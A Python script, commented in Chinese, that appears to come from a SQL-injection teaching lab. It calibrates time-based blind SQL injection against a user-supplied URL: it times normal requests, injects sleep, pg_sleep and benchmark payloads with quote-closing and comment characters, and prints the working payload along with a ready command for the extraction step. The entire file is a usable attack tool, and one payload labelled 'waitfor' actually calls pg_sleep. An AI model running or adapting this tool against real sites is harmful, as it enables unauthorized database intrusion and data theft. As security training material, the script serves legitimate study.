#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
时间盲注：先校准 —— 网络有抖动，阈值定不好会把正常延迟当成"真"
------------------------------------------------------------------
时间盲注是所有盲注里最慢、最容易翻车的一种，翻车原因几乎都是阈值拍脑袋。
正确做法：先量十次正常请求，得到延迟分布，再量一次带 sleep 的，
把阈值定在"正常最大延迟"和"睡眠后延迟"的中间，留足安全边界。
"""
import argparse, statistics, urllib.parse

SLEEPS = [
    ("sleep",     "sleep({s})"),
    ("pg_sleep",  "pg_sleep({s})"),
    ("waitfor",   "1=(select 1 from pg_sleep({s}))"),
    ("benchmark", "benchmark({n},md5('a'))"),
]

def build(url, key, orig, payload, comment, quote):
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[key] = [(orig or "1") + quote + " AND " + payload + comment]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()

def main():
    ap = argparse.ArgumentParser(
        description="时间盲注校准：量基线延迟、试各种 sleep 写法，算出安全的判定阈值。",
        epilog="例：python 05_time/time_calibrate.py --url \"http://lab/vuln/time?id=1\" --param id")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个参数")
    ap.add_argument("--seconds", type=float, default=2, help="测试用的睡眠秒数，默认 2")
    ap.add_argument("--repeat", type=int, default=5, help="基线测量次数，默认 5（越多越准，越慢）")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符")
    ap.add_argument("--base", help="参数原始值")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=20, help="超时秒数，要比睡眠时间长")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    hd = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")

    # ---- 1) 基线 ----
    info("量基线延迟（%d 次正常请求）……" % a.repeat)
    base_lat = []
    for _ in range(a.repeat):
        r = http(a.url, headers=hd, timeout=a.timeout)
        if r.status == 0:
            die("连不上服务器，先确认服务在跑")
        base_lat.append(r.elapsed)
        sys.stdout.write("    %.3fs\r" % r.elapsed)
        sys.stdout.flush()
    print()
    mn, mx, avg = min(base_lat), max(base_lat), statistics.mean(base_lat)
    ok("基线：平均 %.3fs / 最快 %.3fs / 最慢 %.3fs" % (avg, mn, mx))

    # ---- 2) 试各种 sleep ----
    rows, workable = [], []
    for name, tpl in SLEEPS:
        pl = tpl.format(s=a.seconds, n=int(a.seconds * 1000000))
        r = http(build(a.url, key, orig, pl, a.comment, a.quote), headers=hd, timeout=a.timeout)
        delay = r.elapsed
        gain = delay - avg
        good = gain >= a.seconds * 0.6
        rows.append([name, "%.3fs" % delay, "%+.3fs" % gain, "生效" if good else "-"])
        if good:
            workable.append({"name": name, "payload": pl, "delay": delay, "gain": gain})

    if a.json:
        json_out({"url": a.url, "param": key, "base": {"min": mn, "max": mx, "avg": avg},
                  "probes": [{"name": r[0], "delay": r[1], "gain": r[2], "ok": r[3] == "生效"} for r in rows],
                  "workable": workable,
                  "suggest_threshold": round(max(mx, avg) + (a.seconds / 2), 3)})
        return

    print()
    table(rows, ["写法", "耗时", "相对基线", "是否生效"])
    print()
    if workable:
        w = workable[0]
        thr = avg + a.seconds * 0.5
        ok("可用写法：%s（延迟 %.2fs，比基线多 %.2fs）" % (w["name"], w["delay"], w["gain"]))
        info("建议阈值 --threshold %.2f（基线最慢 %.2f，睡 %gs 后约 %.2f，取中点留边界）"
             % (thr, mx, a.seconds, w["delay"]))
        info("下一步：python 05_time/time_engine.py --url \"%s\" --param %s --sleep-text \"%s\" --threshold %.2f"
             % (a.url, key, w["payload"], thr))
    else:
        bad("四种 sleep 写法都没造成明显延迟。可能：")
        print("    1) 不是时间注入（或该参数不是注入点）")
        print("    2) 网络本身就很慢/抖动大，把 --repeat 调大再看基线最慢值")
        print("    3) 权限不足，SLEEP 被禁（MySQL 某些托管环境会禁）")

if __name__ == "__main__":
    main()
